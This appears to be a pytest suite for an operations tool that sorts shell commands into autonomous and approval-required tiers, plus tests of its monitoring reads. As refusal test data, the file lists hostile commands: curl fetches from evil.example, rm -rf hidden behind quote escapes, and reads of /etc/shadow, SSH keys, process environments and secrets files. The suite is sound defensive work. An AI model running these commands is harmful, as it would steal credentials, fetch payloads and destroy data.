    para = _report(alerts=ops_daily.AlertsRead(evaluation_errors=errors)).journal_paragraph()
    assert (
        "· alerts none · evaluation errors 4 transitions across 2 rules, by hour 08-28 13Z (3), 08-29 07Z (1) · checks all pass ·"
        in para
    ), para


@pytest.mark.parametrize("second_chunk", ["at the page limit", "unreachable"])
def test_a_history_not_read_whole_says_nothing_about_evaluation_errors(second_chunk):
    counted = _stamped((_H13, _transition("zcrypto-a", "Alerting (Error)")))
    if second_chunk == "unreachable":
        opener = _failing_after(_rules(), counted)
    else:
        opener = _canned(_rules(), counted, {"data": {"values": [["x"] * ops_daily.HISTORY_PAGE_LIMIT]}})
    read = ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=opener)
    assert read.unreadable
    assert not read.evaluation_errors
    report = _report(alerts=read)
    assert report.exit_code == 2
    assert "evaluation error" not in report.markdown().lower()
    assert "evaluation error" not in report.journal_paragraph().lower()


@pytest.mark.parametrize(
    "cmd",
    [
        # Attached and combined short flags: curl accepts every one of these.
        "curl -XDELETE https://healthchecks.io/api/v3/checks/abc",
        "curl -XPOST https://x/api",
        "curl -d{} https://x/api",
        "curl -T/etc/hosts https://x/up",
        "curl -sO https://x/payload",
        # `-o /dev/null` first, so a scan that stops at the first output flag never sees the -X.
        "curl -fsS -o /dev/null -X DELETE https://healthchecks.io/api/v3/checks/abc",
        # DNS is case-insensitive; the ping check must be too.
        "curl https://HC-PING.com/uuid",
        # An interpreter that can shell out, with no redirect for composition to catch.
        "awk 'BEGIN{system(\"rm -rf /tmp/x\")}'",
        # find's siblings of -exec and -delete.
        r"find /var/log -execdir rm -rf {} \;",
        "find / -fprint /var/lib/foo/marker",
        # A backslash-escaped quote: a naive scanner opens a quote span here, treats the real `;` as
        # data, and the `rm` runs.
        "echo \\' ; rm -rf /var/lib/foo",
        "echo \\' & rm -rf /var/lib/foo",
        # An unbalanced quote: bash refuses it, and so must the classifier rather than parsing on.
        'echo "a ; rm -rf /var/lib/foo',
    ],
)
def test_flag_syntax_interpreters_and_escapes_cannot_launder_a_mutation(cmd):
    """Flag syntax, an interpreter and an escape cannot launder a mutation -- the flag lists are
    ALLOWLISTS per command because a denylist misses the attached form, and the lexer is `shlex`
    because a hand-rolled scanner loses to a backslash."""
    assert ops_daily.classify_action(cmd, host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "cmd,host",
    [
        ("curl -fsS -m 10 -o /dev/null -w '%{http_code}' https://healthchecks.io/", "ops"),
        ("curl -s http://127.0.0.1:12345/metrics", "ops"),
        ("find /var/lib/zcrypto-capture -name '*.parquet' -mmin -3 -ls", "zcrypto"),
        ("sudo docker exec zcrypto-engine zcrypto engine exec-status", "zcrypto"),
    ],
)
def test_the_real_reads_survive_the_allowlists(cmd, host):
    """The allowlists must still admit the runbooks' own GETs and finds -- a guard that refuses
    everything has moved the outage, not removed it."""
    assert ops_daily.classify_action(cmd, host=host, resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    "cmd",
    [
        # `curl -o` WRITES the file it names, on the read path that returns AUTONOMOUS before the
        # protected-object veto runs -- naming the unbackfillable capture dir does not stop it.
        "curl -o /var/lib/zcrypto-capture/x.parquet https://evil.example/p",
        "sudo curl -fsS -o /etc/zcrypto/zcrypto.toml https://evil.example/cfg",
        "curl -O https://evil.example/payload",
        "curl --output /tmp/x https://evil.example/p",
        # A Go template reaches the WHOLE object through a bare root reference, so allowlisting the
        # selectors a format mentions is unsound: `{{.Name}}` is safe and `{{json .}}` beside it
        # marshals ContainerJSON, environment included.
        "docker inspect --format '{{.Name}}{{json .}}' zcrypto-engine",
        'docker inspect --format \'{{.Id}}{{index . "Config" "Env"}}\' zcrypto-engine',
        "docker inspect --format '{{json .}}' zcrypto-engine",
        "docker inspect --format='{{.Name}}{{json .}}' zcrypto-engine",
        "docker inspect -f '{{.Name}}{{json .}}' zcrypto-engine",
        "docker inspect --format '{{range .Config.Env}}{{.}}{{end}}' zcrypto-engine",
        # bash reads a command `logs2` redirecting to a file; a raw replace of the noise token turns
        # it into `docker logs zcrypto-engine` and makes the classifier disagree with the shell.
        "docker logs2>/dev/nullzcrypto-engine",
        # A read that surfaces the trade key is the same defect `docker inspect` is guarded against.
        "cat /opt/zcrypto-capture/logship-secrets.env",
        "sudo cat /etc/zcrypto/secrets.env",
        "grep -r KRAKEN /opt/zcrypto-capture/logship-secrets.env",
        "cat infra/ansible/group_vars/all/vault.yml",
        # A glob and a directory carry no secret-shaped token, so a name-matching veto prints the
        # Loki push password through them while every literal filename above reads clean.
        "sudo cat /opt/zcrypto-capture/*",
        "sudo cat /etc/zcrypto-ops/alloy/*",
        "cat /home/deploy/.ssh/*",
        "grep -rF LOKI /etc/zcrypto-ops/",
        "grep -r . /home/deploy/.ssh/",
        # A first-stage grep naming no file walks the working directory, which over `ssh ops` is the
        # deploy user's home, `.ssh/` included -- a read reaching it through no operand at all.
        "grep -r .",
        "grep -r zcrypto",
        "cat /var/log/../opt/zcrypto-capture/logship-secrets.env",
    ],
)
def test_the_round_four_escapes_are_refused(cmd):
    """Curl's writes, a Go template reaching the whole object, and a secret read through a glob, a
    directory or a bare recursion are PREPARED on every host -- the veto is an allowlist of WHERE a
    command may read, never a denylist of secret-looking names."""
    for host in ("zcrypto", "ops", "nas"):
        assert ops_daily.classify_action(cmd, host=host, resolve=_identity) is ops_daily.Tier.PREPARED, host


@pytest.mark.parametrize(
    "cmd,host",
    [
        ("curl -fsS -m 10 -o /dev/null -w '%{http_code}\\n' https://healthchecks.io/", "ops"),
        ("sudo docker inspect grafana-alloy --format '{{json .Mounts}}'", "ops"),
        (
            "sudo docker inspect zcrypto-ops-liquidations --format '{{.State.Status}} {{.RestartCount}} {{json .Config.Entrypoint}}'",
            "ops",
        ),
        (
            "sudo docker inspect grafana-alloy --format 'img={{.Config.Image}} restarts={{.RestartCount}} started={{.State.StartedAt}} oom={{.State.OOMKilled}}'",
            "ops",
        ),
        ("sudo ls -la /opt/zcrypto-capture/logship-secrets.env", "zcrypto"),
        ("sha256sum /etc/zcrypto-capture/alloy/conf/config.alloy", "zcrypto"),
        ("cat /var/lib/zcrypto-node-textfile/*.prom", "ops"),
        ("grep -rE '^Storage=' /etc/systemd/journald.conf /etc/systemd/journald.conf.d/", "ops"),
        ("sudo cat /var/lib/zcrypto-engine/exec/kill", "zcrypto"),
        ("cat /mnt/zhao-crypto/.pull-status", "nas"),
        ("grep -A3 group_add /etc/zcrypto-ops/alloy/compose.yaml", "ops"),
        ("sudo docker inspect zcrypto-capture --format 'cpus={{.HostConfig.NanoCpus}} mem={{.HostConfig.Memory}}'", "zcrypto"),
    ],
)
def test_the_round_four_fixes_kept_their_true_positives(cmd, host):
    """The narrow vetoes keep their true positives: `-o` admits `/dev/null` so the dead-man probe
    still runs, the format check grammars the ACTIONS rather than banning `json`, and the secret veto
    covers only heads that print file CONTENT, so `ls -la` still answers a permission check."""
    assert ops_daily.classify_action(cmd, host=host, resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    "cmd",
    [
        "docker restart al*",
        "docker stop *",
        "systemctl restart 'zcrypto-*'",
        "systemctl restart zcrypto-*",
        "systemctl stop 'zcrypto-*.service'",
    ],
)
def test_a_mutating_target_is_never_a_glob(cmd):
    """A glob in a mutating container or unit name turns one authorised restart into a mass one, and
    nothing downstream re-checks what it expanded to."""
    assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


def test_the_read_patterns_the_exact_unit_class_must_not_break():
    assert (
        ops_daily.classify_action("systemctl list-timers 'zcrypto-*'", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    )
    assert (
        ops_daily.classify_action("systemctl list-units 'zcrypto-*.service' --all", host="ops", resolve=_identity)
        is ops_daily.Tier.AUTONOMOUS
    )
    assert ops_daily.classify_action("systemctl restart alloy", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    "cmd",
    [
        "sudo cat /proc/1234/environ",
        "cat /proc/self/environ",
        "grep -r KRAKEN /proc/",
        "cat /sys/class/net/eth0/address",
        "sudo cat /etc/systemd/system/zcrypto-engine.service",
        "cat /var/logsecret/keys.txt",
    ],
)
def test_a_read_safe_root_holds_only_what_was_checked(cmd):
    """A read-safe root holds only what was checked: `cat /proc/<pid>/environ` prints the engine's
    live Kraken trade key, and a unit file can carry `Environment=` inline, so only journald's own
    config is listed -- and a root ending in `/` is not widened by a sibling that merely starts with
    its letters."""
    assert ops_daily.classify_action(cmd, host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "cmd",
    [
        "grep -e KRAKEN /opt/zcrypto-capture/logship-secrets.env",
        "grep -e . /opt/zcrypto-capture/logship-secrets.env",
        "sudo grep -e x /home/deploy/.ssh/id_rsa",
        "grep -e X /etc/shadow",
        "grep -in -e ADMIN /etc/zcrypto-ops/alloy/alloy-secrets.env",
        # operand 0 is the secret and operand 1 is safe, so skipping operand 0 passed the command
        "grep -e X /etc/shadow /var/log/syslog",
        "grep --regexp=X /etc/shadow",
        "grep -ie X /etc/shadow",
        # A second `-e` takes the first as its pattern, so real grep reads BOTH operands as files and
        # the one the path check skips is the secret.
        "grep -e -e /etc/shadow /var/log/syslog",
    ],
)
def test_grep_e_does_not_turn_the_first_file_into_the_pattern(cmd):
    """`grep -e X /etc/shadow` must stay PREPARED: no grep shape admits an option that takes the
    pattern, so the operand the path check skips is never a file."""
    assert ops_daily.classify_action(cmd, host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED


def test_the_greps_the_runbooks_actually_run():
    for cmd in (
        "grep -rE '^Storage=' /etc/systemd/journald.conf /etc/systemd/journald.conf.d/",
        "grep -A3 group_add /etc/zcrypto-ops/alloy/compose.yaml",
        "sudo docker logs grafana-alloy --since 1h 2>&1 | grep -iE 'collector|error'",
    ):
        assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS, cmd


def test_the_R_spelling_of_a_recursion_classifies_prepared():
    """Three commands carrying `-R` classify PREPARED while their `-r` twins stay AUTONOMOUS. The
    universal behind these three is the shape sweep below; neither says anything about an operand
    that is itself a symlink, which `-r` and a bare `grep` read through just as `-R` does."""
    safe = "'^Storage=' /etc/systemd/journald.conf /etc/systemd/journald.conf.d/"
    for refused, passing in (
        (f"grep -RE {safe}", f"grep -rE {safe}"),
        ("grep -R Storage /var/log/", "grep -r Storage /var/log/"),
        ("grep -sRah X /var/log/", "grep -srah X /var/log/"),
    ):
        assert ops_daily.classify_action(refused, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED, refused
        assert ops_daily.classify_action(passing, host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS, passing


@pytest.mark.parametrize(
    ("refused", "passing"),
    [
        # A recursion switch reads a tree no operand names.
        ("grep -r SECRET", "grep -r SECRET /var/log/"),
        # ugrep recurses on an `--include` whose glob holds a `/`, so an admitted FILTER flag reaches
        # that same tree with no recursion switch anywhere in the command.
        ("grep --include='sub/' SECRET", "grep --include='sub/' SECRET /var/log/"),
        ("grep --include='**/*.conf' SECRET", "grep --include='**/*.conf' SECRET /var/log/"),
        # No switch at all: with no file and no stage before it, grep reads a stdin the pass never
        # supplies.
        ("grep SECRET", "grep SECRET /var/log/syslog"),
        ("cat", "cat /var/log/syslog"),
    ],
)
def test_a_first_stage_content_head_naming_no_file_is_refused(refused, passing):
    """A first-stage `cat` or `grep` with an empty file list is PREPARED, and the same command naming
    a read-safe file is AUTONOMOUS: what decides is the file list, never which flag was spelled."""
    assert ops_daily.classify_action(refused, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED, refused
    assert ops_daily.classify_action(passing, host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS, passing


@pytest.mark.parametrize(
    ("flag", "spec", "cmd"),
    [
        ("--recursive", None, "grep --recursive SECRET"),
        # `-d recurse` recurses where GNU grep reads it, and takes its mode as a separate word.
        ("-d", ops_daily._NAME, "grep -d recurse SECRET"),
    ],
)
def test_the_refusal_reads_the_file_list_and_not_the_flag_table(monkeypatch, flag, spec, cmd):
    """A grep shape widened to admit a recursion flag no real shape takes still refuses the command
    when it names no file, and still passes it when it names a read-safe one."""
    for unwidened in (cmd, f"{cmd} /var/log/"):
        assert ops_daily.classify_action(unwidened, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED, (
            f"unwidened: {unwidened}"
        )
    widened = tuple(
        dataclasses.replace(shape, flags={**shape.flags, flag: spec}) if shape.head == ("grep",) else shape
        for shape in ops_daily._FIRST_STAGE_SHAPES
    )
    monkeypatch.setattr(ops_daily, "_FIRST_STAGE_SHAPES", widened)
    assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED, cmd
    assert ops_daily.classify_action(f"{cmd} /var/log/", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS, cmd


def test_no_shape_table_admits_a_content_head_reading_outside_the_safe_roots(monkeypatch):
    """A table is DISCOVERED off the module, never listed here, and each is given in turn a grep shape
    carrying a `-m` no real shape admits -- the read that reaches `/etc/shadow` stays PREPARED wherever
    the stage it rides sits, and the same read under `/var/log/` passes, so the refusal is the veto's
    and not the injection failing to match."""
    tables = sorted(name for name in vars(ops_daily) if name.endswith("_SHAPES"))
    print("shape tables discovered on ops_daily:", tables)
    assert tables, "no shape table discovered -- the sweep, not the classifier, is what failed"
    injected = ops_daily._Shape(
        ("grep",),
        {"-m": ops_daily._INT},
        arity=(1, 2),
        classes=(ops_daily._PATTERN, ops_daily._FILEREF),
    )
    # The first stage and a pipeline stage are matched against different tables, so the same read is
    # put in both positions: whichever table a name turns out to hold, one of the two consults it.
    positions = ("grep -m 5 X {}", "docker ps | grep -m 5 X {}")
    for name in tables:
        monkeypatch.setattr(ops_daily, name, getattr(ops_daily, name) + (injected,))
        for position in positions:
            cmd = position.format("/etc/shadow")
            assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED, (name, cmd)
        assert any(
            ops_daily.classify_action(position.format("/var/log/syslog"), host="ops", resolve=_identity)
            is ops_daily.Tier.AUTONOMOUS
            for position in positions
        ), f"{name}: the injected shape matched no stage, so the refusals above prove nothing"
        monkeypatch.undo()


@pytest.mark.parametrize(
    "cmd",
    [
        "cat /etc/systemd/journald.conf.evil",
        "cat /etc/zcrypto-ops/alloy/compose.yamlxsecrets.env",
        "cat /etc/zcrypto-ops/alloy/compose.yaml.bak",
        "cat /etc/machine-id-backup/secrets",
    ],
)
def test_a_single_file_root_does_not_admit_names_that_extend_it(cmd):
    """A file root matches EXACTLY: `/etc/zcrypto-ops/alloy/` holds alloy-secrets.env beside the
    compose file it lists, so a `compose.yaml.bak` admitted by prefix would be a door onto that
    directory."""
    assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


def test_the_exact_file_roots_still_read():
    for cmd in (
        "grep -rE '^Storage=' /etc/systemd/journald.conf /etc/systemd/journald.conf.d/",
        "grep -A3 group_add /etc/zcrypto-ops/alloy/compose.yaml",
        "cat /etc/machine-id",
    ):
        assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS, cmd


def test_every_directory_read_root_ends_in_a_slash():
    """A `_READ_SAFE_DIRS` entry added without its trailing slash silently becomes a prefix again and
    admits every sibling whose name merely extends it -- so dirs end in `/` and files never do."""
    assert all(root.endswith("/") for root in ops_daily._READ_SAFE_DIRS), ops_daily._READ_SAFE_DIRS
    assert not any(f.endswith("/") for f in ops_daily._READ_SAFE_FILES), ops_daily._READ_SAFE_FILES


def test_the_log_read_uses_lokis_query_path_not_prometheuss(monkeypatch):
    """Loki answers under `/loki/api/v1/query`; `/api/v1/query` is Prometheus's and 404s there, so
    this asserts the path and the datasource uid, not the parse."""
    monkeypatch.delenv("GRAFANA_LOKI_DS_UID", raising=False)
    opener = _recording({"data": {"result": []}})
    ops_daily.read_logs("tok", window=DAY, opener=opener)
    assert len(opener.urls) == 1
    assert "/loki/api/v1/query" in opener.urls[0], opener.urls[0]
    assert "/uid/grafanacloud-logs/" in opener.urls[0], opener.urls[0]


def test_the_prometheus_reads_keep_the_prometheus_query_path():
    """The same proxy helper serves both datasources, so widening it for Loki must not move these."""
    opener = _recording({"data": {"result": []}})
    ops_daily.read_verdict("tok", opener=opener)
    assert opener.urls and all("/api/v1/query" in u and "/loki/" not in u for u in opener.urls), opener.urls
    assert all("/uid/grafanacloud-prom/" in u for u in opener.urls), opener.urls


@pytest.mark.parametrize(
    "exc",
    [
        TimeoutError("timed out"),
        ConnectionResetError("reset by peer"),
        http.client.RemoteDisconnected("closed without response"),
        http.client.IncompleteRead(b"half"),
        urllib.error.URLError("dns"),
        urllib.error.HTTPError("u", 502, "bad gateway", {}, None),
    ],
)
def test_a_transport_failure_is_an_unreadable_source_not_a_crash(exc):
    """urllib wraps `OSError` only around the REQUEST, so a transport failure below it escapes a
    `URLError`-only catch and, uncaught, exits 1 -- ATTENTION -- for a source the pass could not
    read, inverting the module's contract."""
    for read, kwargs in (
        (ops_daily.read_logs, {"window": DAY}),
        (ops_daily.read_alerts, {"now": NOW, "window": DAY}),
        (ops_daily.read_deadmen, {}),
    ):
        result = read("tok", opener=_raises(exc), **kwargs)
        assert result.unreadable, f"{read.__name__} let {type(exc).__name__} escape"


def test_a_verdict_read_that_could_not_be_read_exits_2_not_1():
    """`read_verdict` reports through its checks, so a read it could not make must still reach
    `Report.unreadable` and exit 2 -- an isolated timeout on the verdict query alone otherwise says
    the FLEET is wrong."""
    checks = ops_daily.read_verdict("tok", opener=_raises(TimeoutError("timed out")))
    assert checks and all(c.value.startswith("unreadable:") for c in checks), checks
    report = ops_daily.build_report(
        alerts=ops_daily.AlertsRead(),
        logs=ops_daily.LogsRead(),
        deadmen=ops_daily.DeadmenRead(),
        verdict=checks,
        deploys=[],
        reminders=ops_daily.RemindersRead(),
        now=NOW,
    )
    assert report.unreadable, "a verdict the pass could not read is an unreadable SOURCE"
    assert report.exit_code == 2, report.exit_code


def test_a_healthy_but_empty_verdict_is_not_an_unreadable_source():
    """The true positive the old assertion could not tell apart: `(no series)` is a FAIL, not a gap."""
    checks = ops_daily.read_verdict("tok", opener=_canned({"data": {"result": []}}))
    report = ops_daily.build_report(
        alerts=ops_daily.AlertsRead(),
        logs=ops_daily.LogsRead(),
        deadmen=ops_daily.DeadmenRead(),
        verdict=checks,
        deploys=[],
        reminders=ops_daily.RemindersRead(),
        now=NOW,
    )
    assert not report.unreadable, report.unreadable
    assert report.exit_code == 1, report.exit_code


def test_a_shape_changed_payload_is_an_unreadable_source_not_a_crash():
    """A 200 whose body changed shape is an unreadable source, not a `KeyError` past the guard."""
    bad = {"data": {"result": [{"metric": {}, "vaIue": [0, "1"]}]}}
    assert ops_daily.read_logs("tok", window=DAY, opener=_canned(bad)).unreadable
    checks = ops_daily.read_verdict("tok", opener=_canned(bad))
    assert checks and all(c.value.startswith("unreadable:") for c in checks), checks


def test_a_vault_that_cannot_be_read_exits_2(monkeypatch, capsys):
    """The vault is a source too: a locked GPG agent raises `CalledProcessError`, which `_UNREACHABLE`
    does not cover, so the pass exits 2 and names it rather than exiting 1, the traceback kept on stderr."""

    def boom(*a, **k):
        raise subprocess.CalledProcessError(2, ["vault-pass.sh"])

    monkeypatch.setattr(ops_daily.grafana_auth, "vault_var", boom)
    assert ops_daily.main(["report"]) == 2
    assert "the vault could not be read" in capsys.readouterr().out


def test_a_bad_since_suffix_is_a_usage_error_not_a_traceback():
    assert ops_daily.main(["report", "--since", "24w"]) == 2
    assert ops_daily.main(["report", "--since", "abc"]) == 2


def _a_quiet_pass(monkeypatch) -> dict:
    """Every reader stubbed to an empty read that records the URL it would have built its request from."""
    seen: dict = {"vault": [], "urls": []}
    monkeypatch.setattr(
        ops_daily.grafana_auth, "vault_var", lambda name, vault_file: seen["vault"].append((name, vault_file)) or "tok"
    )

    def reading(empty):
        return lambda *a, **k: seen["urls"].append(ops_daily.GRAFANA_URL) or empty

    monkeypatch.setattr(ops_daily, "read_alerts", reading(ops_daily.AlertsRead()))
    monkeypatch.setattr(ops_daily, "read_logs", reading(ops_daily.LogsRead()))
    monkeypatch.setattr(ops_daily, "read_deadmen", reading(ops_daily.DeadmenRead(via_prometheus=0.0)))
    monkeypatch.setattr(ops_daily, "read_verdict", reading([]))
    monkeypatch.setattr(ops_daily, "read_reminders", reading(ops_daily.RemindersRead()))
    monkeypatch.setattr(ops_daily, "read_deploys", lambda *a, **k: [])
    monkeypatch.setattr(ops_daily, "host_read", _host_answering(StampEpoch=str(int(datetime.now(timezone.utc).timestamp()))))
    monkeypatch.setattr(ops_daily, "soak_run", _soak_answering(_a_current_soak_payload()))
    return seen


def test_the_pass_reads_the_node_with_its_token(monkeypatch, capsys):
    seen = _a_quiet_pass(monkeypatch)
    assert ops_daily.main(["report", "--since", "24h"]) == 0
    mon = ops_daily.grafana_auth.STACKS["mon"]
    assert seen["vault"] == [(mon.token_var, mon.vault_file)]
    assert set(seen["urls"]) == {"https://zcrypto-mon.zhaow.me"} and len(seen["urls"]) == 5


def test_a_truncated_sample_array_is_an_unreadable_source_too():
    """A sample array too short to index is an unreadable source, not an `IndexError` past the parse."""
    truncated = {"data": {"result": [{"metric": {}, "value": [0]}]}}
    assert ops_daily.read_logs("tok", window=DAY, opener=_canned(truncated)).unreadable
    assert ops_daily.read_deadmen("tok", opener=_canned(truncated)).unreadable
    checks = ops_daily.read_verdict("tok", opener=_canned(truncated))
    assert checks and all(c.value.startswith("unreadable:") for c in checks), checks


@pytest.mark.parametrize(
    "schema,values",
    [
        # `time` gone: t_idx falls back to 0 and resolves to the SAME column as `line`, so the
        # dict passes the line check and `stamp / 1000` divides a dict by an int.
        ({"fields": [{"name": "line"}, {"name": "labels"}]}, [[{"ruleUID": "u", "current": "Alerting"}], [{}]]),
        # `time` as RFC3339 strings, the other realistic drift of this frame.
        (
            {"fields": [{"name": "time"}, {"name": "line"}, {"name": "labels"}]},
            [["2026-08-29T02:00:00Z"], [{"ruleUID": "u", "current": "Alerting"}], [{}]],
        ),
    ],
)
def test_a_history_frame_whose_time_column_drifted_is_read_not_fatal(schema, values):
    """A history frame whose `time` column drifted reads as no transitions and no unreadable source:
    `TypeError` sits outside `_UNREACHABLE`, so an unguarded division would take the pass down with
    no report at all."""
    read = ops_daily.read_alerts(
        "tok", now=NOW, window=DAY, opener=_canned(_rules(), {"schema": schema, "data": {"values": values}})
    )
    assert read.unreadable is None
    assert read.fired_in_window == []


def test_every_endpoint_the_instrument_builds_is_pinned(monkeypatch):
    """Every endpoint the module builds is pinned by path and datasource uid -- here, or in
    `test_the_log_read_uses_lokis_query_path_not_prometheuss` and
    `test_the_prometheus_reads_keep_the_prometheus_query_path`. A reader added without a pin is
    caught by nothing but this sentence."""
    monkeypatch.setenv("GRAFANA_LOKI_DS_UID", ops_daily.LOKI_DS_UID_DEFAULT)
    monkeypatch.setattr(ops_daily, "_readonly_key", lambda: "k")

    alerts = _recording(_rules(), _EMPTY_HISTORY)
    ops_daily.read_alerts("tok", now=NOW, window=DAY, opener=alerts)
    assert any(u.endswith("/api/prometheus/grafana/api/v1/rules") for u in alerts.urls), alerts.urls
    history = [u for u in alerts.urls if "/rules/history" in u]
    assert history, alerts.urls
    assert all("from=" in u and "to=" in u and "limit=" in u for u in history), history

    deadmen = _recording({"data": {"result": []}}, {"checks": []})
    ops_daily.read_deadmen("tok", opener=deadmen)
    assert any("/uid/%s/api/v1/query" % ops_daily.PROM_DS_UID in u for u in deadmen.urls), deadmen.urls
    assert any(u == "https://zcrypto-hc.zhaow.me/api/v3/checks/" for u in deadmen.urls), deadmen.urls
    assert not any("/loki/" in u for u in deadmen.urls), deadmen.urls


def test_the_journal_paragraph_carries_warnings_when_there_are_any():
    """The journal paragraph counts WARNING beside ERROR/CRITICAL and keeps the two figures apart --
    a healthy fleet talks in warnings."""
    logs = ops_daily.LogsRead(
        counts=[
            ops_daily.LogCount(host="zcrypto", container="capture", level="WARNING", count=1201),
            ops_daily.LogCount(host="zcrypto-red", container="capture", level="WARNING", count=601),
            # An ERROR beside them, or the LEVEL FILTER is unpinned: summing every count rather than
            # just the warnings survives a WARNING-only fixture.
            ops_daily.LogCount(host="ops", container="liquidations", level="ERROR", count=2),
        ]
    )
    para = ops_daily.build_report(
        alerts=ops_daily.AlertsRead(),
        logs=logs,
        deadmen=ops_daily.DeadmenRead(),
        verdict=[],
        deploys=[],
        reminders=ops_daily.RemindersRead(),
        now=NOW,
    ).journal_paragraph()
    assert "1802 WARNING" in para, para
    assert "2 ERROR/CRITICAL" in para, para


def test_the_journal_paragraph_stays_quiet_when_nothing_warned():
    """The true positive: a genuinely silent day must not grow a clause saying so."""
    para = ops_daily.build_report(
        alerts=ops_daily.AlertsRead(),
        logs=ops_daily.LogsRead(),
        deadmen=ops_daily.DeadmenRead(),
        verdict=[],
        deploys=[],
        reminders=ops_daily.RemindersRead(),
        now=NOW,
    ).journal_paragraph()
    assert "WARNING" not in para, para


# --- spec 00107 D3: the reminders are read from the source that actually knows ------------------------------


def _register(tmp_path, *rows, decoy=True, preamble=False):
    """A register whose log holds `rows` (first-cell, fetched-at), plus by default a dated 2099 table
    after the NEXT heading, which a parser blind to section boundaries reads. Two more placements: the
    un-numbered row sits inside the log and LAST, where only `_LOG_ROW`'s `#\\d+` rejects it, and
    `preamble=True`'s row sits above the FIRST heading -- pass it with no rows, or they outvote it."""
    text = [
        "# Kraken reference-data snapshot register",
        "",
        *(["| #8 (above every heading) | 2098-01-01T00:00:00+00:00 | x |", ""] if preamble else []),
        "## Provenance",
        "",
        "| Sweep | Fetched at (UTC) |",
        "| -- | -- |",
        "",
        "## Re-confirmation log",
        "",
        "Prose before the table, with a date in it: 2031-01-01.",
        "",
        "| Sweep | Fetched at (UTC) | Full response |",
        "| -- | -- | -- |",
        *[f"| {first} | {fetched} | 1429 pairs / 824 assets |" for first, fetched in rows],
        "| not a sweep row | 2000-01-01T00:00:00+00:00 | x |",
        "",
    ]
    if decoy:
        text += ["## Deferred: account-gated facts", "", "| #9 (decoy) | 2099-01-01T00:00:00+00:00 | x |", ""]
    path = tmp_path / "register.md"
    path.write_text("\n".join(text))
    return path


def test_the_last_sweep_date_is_read_from_the_real_register_not_a_fixture_shaped_to_the_parser():
    """`last_sweep_date` returns the committed register's LAST log row -- the bound is `>=` the second
    row's date so it does not rot as sweeps append, and the assertion beside it re-derives the answer
    by slicing the section out by heading, honouring the same boundary by a different mechanism."""
    found = ops_daily.last_sweep_date(ops_daily.REGISTER)
    assert found is not None and found >= date(2026, 8, 4), found
    log = ops_daily.REGISTER.read_text().split("\n## Re-confirmation log\n", 1)[1].split("\n## ", 1)[0]
    rows = [line for line in log.splitlines() if line.startswith("| #")]
    assert found.isoformat() in rows[-1], (found, rows[-1])


def test_the_real_registers_newest_log_row_is_the_one_its_header_names():
    """The `**Fetched at:**` header is rewritten in the same sweep step that appends the row, so a newest
    row `_LOG_ROW` skips -- `|  #3`, `| Sweep 3` -- makes the previous row answer and the two disagree."""
    text = ops_daily.REGISTER.read_text()
    header = re.search(r"^\*\*Fetched at:\*\* (\d{4}-\d{2}-\d{2})T", text, re.MULTILINE)
    assert header is not None, "the register's `**Fetched at:**` header is gone"
    assert ops_daily.last_sweep_date(ops_daily.REGISTER) == date.fromisoformat(header.group(1))


def test_the_last_row_of_the_log_wins_and_tables_outside_it_are_ignored(tmp_path):
    register = _register(
        tmp_path, ("#0 (Phase 0, iter-002)", "2026-07-07T03:29:00+00:00"), ("#1 (monthly, 2026-08-04)", "2026-08-04T10:40:09+00:00")
    )
    assert ops_daily.last_sweep_date(register) == date(2026, 8, 4)


def test_a_log_with_no_dated_row_reads_as_none_never_as_a_date_from_elsewhere(tmp_path):
    assert ops_daily.last_sweep_date(_register(tmp_path)) is None
    assert ops_daily.last_sweep_date(_register(tmp_path, decoy=False)) is None
    # Above the FIRST heading, where only the gate's own initializer can reject the row -- the two
    # cases above are decided by a `## ` line reassigning `in_log`, so they pass unchanged if the
    # gate starts open.
    assert ops_daily.last_sweep_date(_register(tmp_path, preamble=True)) is None


@pytest.mark.parametrize(
    "last,expected",
    [
        (date(2026, 8, 4), date(2026, 9, 4)),
        (date(2026, 12, 4), date(2027, 1, 4)),
        (date(2026, 1, 31), date(2026, 2, 28)),
    ],
)
def test_the_monthly_cadence_is_a_calendar_month_with_the_day_clamped(last, expected):
    """The sweep reminders were armed a calendar month apart (2026-08-04 -> 2026-09-04), not 30 days."""
    assert ops_daily._a_month_after(last) == expected


_TWO_SWEEPS = (("#0 (Phase 0, iter-002)", "2026-07-07T03:29:00+00:00"), ("#1 (monthly, 2026-08-04)", "2026-08-04T10:40:09+00:00"))


def _reminder(read, name):
    (found,) = [r for r in read.reminders if r.name == name]
    return found


@pytest.mark.parametrize(
    "now,status,owed",
    [
        (datetime(2026, 8, 30, 3, 0, tzinfo=timezone.utc), "due in 5 days", False),
        (datetime(2026, 9, 4, 3, 0, tzinfo=timezone.utc), "due in 0 days", True),
        (datetime(2026, 9, 10, 3, 0, tzinfo=timezone.utc), "OVERDUE by 6 days", True),
    ],
)
def test_the_refdata_reminder_is_computed_from_the_register_and_the_monthly_cadence(tmp_path, now, status, owed):
    """A lost Slack message costs nothing: due-ness is derived from repo state every day."""
    read = ops_daily.read_reminders(now=now, register=_register(tmp_path, *_TWO_SWEEPS))
    refdata = _reminder(read, "refdata sweep")
    assert refdata.status.startswith(status), refdata.status
    assert "2026-08-04" in refdata.status, refdata.status
    assert refdata.owed is owed
